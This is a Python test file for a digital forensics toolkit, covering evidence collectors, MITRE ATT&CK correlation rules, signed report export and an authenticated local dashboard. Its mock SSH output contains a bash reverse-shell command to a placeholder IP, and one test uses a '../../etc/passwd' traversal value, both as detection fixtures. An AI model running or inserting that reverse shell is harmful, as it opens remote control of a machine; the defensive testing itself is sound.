# SPDX-License-Identifier: GPL-3.0-or-later
"""Unit and end-to-end tests for Playbooks, Collectors, Correlation, Reporting & Dashboard."""

from __future__ import annotations

import importlib.util
import json
import os
from pathlib import Path
import shutil
import tempfile
import threading
import unittest
from urllib.error import HTTPError
from urllib.request import Request, urlopen

from vestara.case.db import CaseWorkspace
from vestara.correlation.engine import CorrelationEngine
from vestara.dashboard.server import create_dashboard_server
from vestara.evidence.custody import CustodyChain
from vestara.evidence.manifest import verify_signed_manifest
from vestara.orchestrator.collectors.live_ssh.collector import LiveSshCollector
from vestara.orchestrator.collectors.offline.collector import OfflineCollector
from vestara.orchestrator.playbook import PlaybookStep, load_playbook
from vestara.orchestrator.runner import PlaybookRunner
from vestara.reporting.report import export_case_report_package

REPO_ROOT = Path(__file__).resolve().parents[3]
_SYNTH_PATH = REPO_ROOT / "testdata" / "scripts" / "make-synthetic-compromise.py"
_SPEC = importlib.util.spec_from_file_location("make_synthetic_compromise", _SYNTH_PATH)
assert _SPEC and _SPEC.loader
_SYNTH_MOD = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(_SYNTH_MOD)
populate_synthetic_root = _SYNTH_MOD.populate_synthetic_root


class TestOrchestratorCorrelationReporting(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp_dir = Path(tempfile.mkdtemp(prefix="vestara-test-m345-"))
        self.keystore_dir = self.tmp_dir / "isolated-keystore"
        self._prev_ks = os.environ.get("VESTARA_KEY_STORE")
        os.environ["VESTARA_KEY_STORE"] = str(self.keystore_dir)

    def tearDown(self) -> None:
        if self._prev_ks is None:
            os.environ.pop("VESTARA_KEY_STORE", None)
        else:
            os.environ["VESTARA_KEY_STORE"] = self._prev_ks
        shutil.rmtree(self.tmp_dir, ignore_errors=True)

    def test_collector_architectural_separation_and_path_traversal(self) -> None:
        root = populate_synthetic_root(self.tmp_dir / "rootfs")
        offline = OfflineCollector(root)

        # Offline collector must reject live_processes steps
        with self.assertRaises(ValueError):
            offline.collect_step(
                PlaybookStep(
                    step_id="bad",
                    title="bad",
                    collector="live_processes",
                    target="ps_auxww",
                )
            )

        # Offline collector must reject ../ path traversal outside mounted root
        with self.assertRaises(ValueError):
            offline.collect_step(
                PlaybookStep(
                    step_id="escape",
                    title="escape",
                    collector="offline_passwd",
                    target="../../etc/passwd",
                )
            )

        # Live SSH collector must reject offline_passwd steps
        live = LiveSshCollector(
            ssh_target="root@10.0.0.5",
            command_runner=lambda ctype, cmd: b"ok\n",
        )
        with self.assertRaises(ValueError):
            live.collect_step(
                PlaybookStep(
                    step_id="bad_off",
                    title="bad_off",
                    collector="offline_passwd",
                    target="/etc/passwd",
                )
            )

    def test_end_to_end_offline_and_live_correlation_report_and_dashboard(self) -> None:
        case_dir = self.tmp_dir / "case-01"
        ws, _ = CaseWorkspace.initialize(
            root_dir=case_dir,
            case_id="CASE-2026-DFIR-100",
            examiner="Abdul Haadi",
            title="Synthetic Compromised Gateway Investigation",
        )

        # 1. Populate synthetic compromised disk root and run offline playbook
        synth_root = populate_synthetic_root(self.tmp_dir / "mounted_evidence")
        offline_pb = load_playbook(REPO_ROOT / "vestara" / "playbooks" / "disk-image-offline.yaml")
        runner = PlaybookRunner(ws)
        off_arts = runner.run_offline_playbook(offline_pb, synth_root, actor="Abdul Haadi")
        self.assertEqual(len(off_arts), 5)
        self.assertTrue(all(a.acquisition_mode == "offline" for a in off_arts))

        # 2. Run live SSH playbook using deterministic mock SSH transport
        def fake_ssh_runner(collector_type: str, remote_cmd: str) -> bytes:
            if collector_type == "live_processes":
                return (
                    b"USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND\n"
                    b"root 4112 0.1 0.2 12000 3200 ? S 08:13 0:00 /bin/bash -c /bin/bash -i >& /dev/tcp/198.51.100.77/4444 0>&1\n"
                )
            if collector_type == "live_network_sockets":
                return (
                    b"Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
                    b"tcp ESTAB 0 0 10.0.2.15:49222 198.51.100.77:4444 users:((\"bash\",pid=4112,fd=3))\n"
                )
            return b"mock-live-output\n"

        live_pb = load_playbook(REPO_ROOT / "vestara" / "playbooks" / "linux-compromise-live.yaml")
        live_collector = LiveSshCollector(
            ssh_target="root@10.0.2.15",
            ssh_port=22,
            command_runner=fake_ssh_runner,
        )
        live_arts = runner.run_live_ssh_playbook(live_pb, live_collector, actor="Abdul Haadi")
        self.assertEqual(len(live_arts), 6)
        self.assertTrue(all(a.acquisition_mode == "live" for a in live_arts))

        # 3. Run Correlation Engine and verify MITRE ATT&CK findings & provenance
        engine = CorrelationEngine(ws)
        events, findings = engine.run(actor="Abdul Haadi")
        self.assertGreaterEqual(len(events), 12)
        rule_ids = {f.rule_id for f in findings}
        for expected_rule in (
            "VESTARA-RULE-001",  # SSH brute force -> login
            "VESTARA-RULE-002",  # Suspicious sudo escalation
            "VESTARA-RULE-003",  # Unauthorized UID 0 account
            "VESTARA-RULE-004",  # Malicious cron job
            "VESTARA-RULE-005",  # SSH authorized_keys backdoor
            "VESTARA-RULE-006",  # Post-exploitation shell history
            "VESTARA-RULE-007",  # Live volatile reverse shell / socket
            "VESTARA-RULE-008",  # Multi-stage intrusion chain
        ):
            self.assertIn(expected_rule, rule_ids)

        chain_finding = next(f for f in findings if f.rule_id == "VESTARA-RULE-008")
        self.assertEqual(chain_finding.acquisition_modes, ["live", "offline"])
        self.assertTrue(all(len(p["artifact_sha256"]) == 64 for p in chain_finding.provenance))

        # 4. Export HTML report & signed manifest bundle and verify offline
        export_dir = self.tmp_dir / "report-export"
        exported = export_case_report_package(ws, export_dir, actor="Abdul Haadi")
        self.assertTrue(exported["report_html"].exists())
        self.assertTrue(exported["summary_json"].exists())
        self.assertTrue(exported["manifest_json"].exists())

        html_text = exported["report_html"].read_text(encoding="utf-8")
        self.assertIn("CASE-2026-DFIR-100", html_text)
        self.assertIn("VESTARA-RULE-008", html_text)
        self.assertIn("T1110.001", html_text)

        man_ver = verify_signed_manifest(exported["manifest_json"])
        self.assertTrue(man_ver.valid, msg=f"Manifest verification failed: {man_ver.errors}")

        with ws.connect() as conn:
            cust_ver = CustodyChain(conn).verify_chain()
        self.assertTrue(cust_ver.valid, msg=f"Custody verification failed: {cust_ver.errors}")
        self.assertGreaterEqual(cust_ver.checkpoints_checked, 4)

        # 5. Test local-only web dashboard
        with self.assertRaises(ValueError):
            create_dashboard_server(case_dir, host="0.0.0.0", port=0)

        srv = create_dashboard_server(case_dir, host="127.0.0.1", port=0)
        port = srv.server_address[1]
        auth_token = srv.vestara_state.auth_token
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        try:
            # Unauthenticated API access must fail closed with 401 Unauthorized
            with self.assertRaises(HTTPError) as unauth_ctx:
                urlopen(f"http://127.0.0.1:{port}/api/findings", timeout=5)
            self.assertEqual(unauth_ctx.exception.code, 401)

            # Authenticated API access succeeds
            req = Request(
                f"http://127.0.0.1:{port}/api/findings",
                headers={"Authorization": f"Bearer {auth_token}"},
            )
            with urlopen(req, timeout=5) as resp:
                self.assertEqual(resp.status, 200)
                api_findings = json.loads(resp.read().decode("utf-8"))
                self.assertEqual(len(api_findings), len(findings))

            # Unauthenticated GET / serves login shell without leaking any auth token
            with urlopen(f"http://127.0.0.1:{port}/", timeout=5) as resp:
                self.assertEqual(resp.status, 200)
                body = resp.read().decode("utf-8")
                self.assertIn("VESTARA OS", body)
                self.assertNotIn(auth_token, body)
        finally:
            srv.shutdown()
            srv.server_close()

        # 6. Verify tamper detection on collected artifact file
        tampered_art = Path(off_arts[0].stored_path)
        tampered_art.write_text("TAMPERED CONTENT\n", encoding="utf-8")
        with self.assertRaises(ValueError):
            engine.run(actor="Abdul Haadi")


if __name__ == "__main__":
    unittest.main()
